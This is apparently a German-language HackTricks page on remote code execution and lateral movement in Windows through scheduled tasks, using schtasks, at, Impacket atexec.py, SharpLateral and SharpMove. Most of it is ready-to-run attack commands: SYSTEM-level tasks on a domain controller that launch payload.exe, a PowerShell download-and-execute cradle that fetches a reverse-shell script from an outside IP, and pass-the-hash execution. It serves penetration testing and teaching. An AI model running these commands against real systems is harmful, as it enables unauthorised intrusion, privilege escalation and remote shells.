# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Funktionsweise

Mit administrativem Zugriff auf einen Windows-Host kann ein Operator remote eine geplante Aufgabe erstellen und starten. Die Option `/S` wählt den Remote-Host aus, `/U` und `/P` geben bei Bedarf Anmeldedaten zum Erstellen der Aufgabe an, und `/RU` legt das Konto fest, unter dem die Aufgabe ausgeführt wird. Der mit `/TR` angegebene Befehl muss auf dem Remote-System vorhanden sein.<sup>[[1]](#references)</sup>

Mit dem älteren Befehl `at` lässt sich ebenfalls ein Befehl auf einem Remote-Host planen, wenn der Zeitplandienst ausgeführt wird. Geplante Aufträge werden unter dem Dienstkonto ausgeführt, das üblicherweise `SYSTEM` ist:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Erstellen Sie die Aufgabe und starten Sie sie anschließend:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Zum Beispiel:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Für eine wöchentlich wiederkehrende Aufgabe verwenden Sie einen gültigen Wochenplan und geben Sie den Wochentag ausdrücklich an:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Eine Aufgabenaktion kann PowerShell auch direkt aufrufen. Das folgende Laborbeispiel lädt ein Skript herunter und führt es aus; hosten Sie die Nutzlast nur auf einer für die Prüfung autorisierten Infrastruktur:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Impacket's `atexec.py` automatisiert die Remote-Befehlsausführung über den Aufgabenplanungsdienst und unterstützt die Authentifizierung per Kennwort, NTLM-Hash oder Kerberos.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` über SMB

Befehle über die Aufgabenplanung ausführen (über _\pipe\atsvc_ per SMB).\
Unter **Kali** befindet es sich unter /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral und SharpMove

SharpLateral bietet eine Methode zur Ausführung über geplante Aufgaben:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove bietet eine weitere Implementierung des Aufgabenplanungsdienstes:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Weitere Informationen zur [**Verwendung von schtasks mit Silver Tickets finden Sie hier**](../active-directory-methodology/silver-ticket.md#host).

Entfernen Sie Testaufgaben nach der Verwendung:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Microsoft Learn – schtasks create](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket – atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn – Befehl `at`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
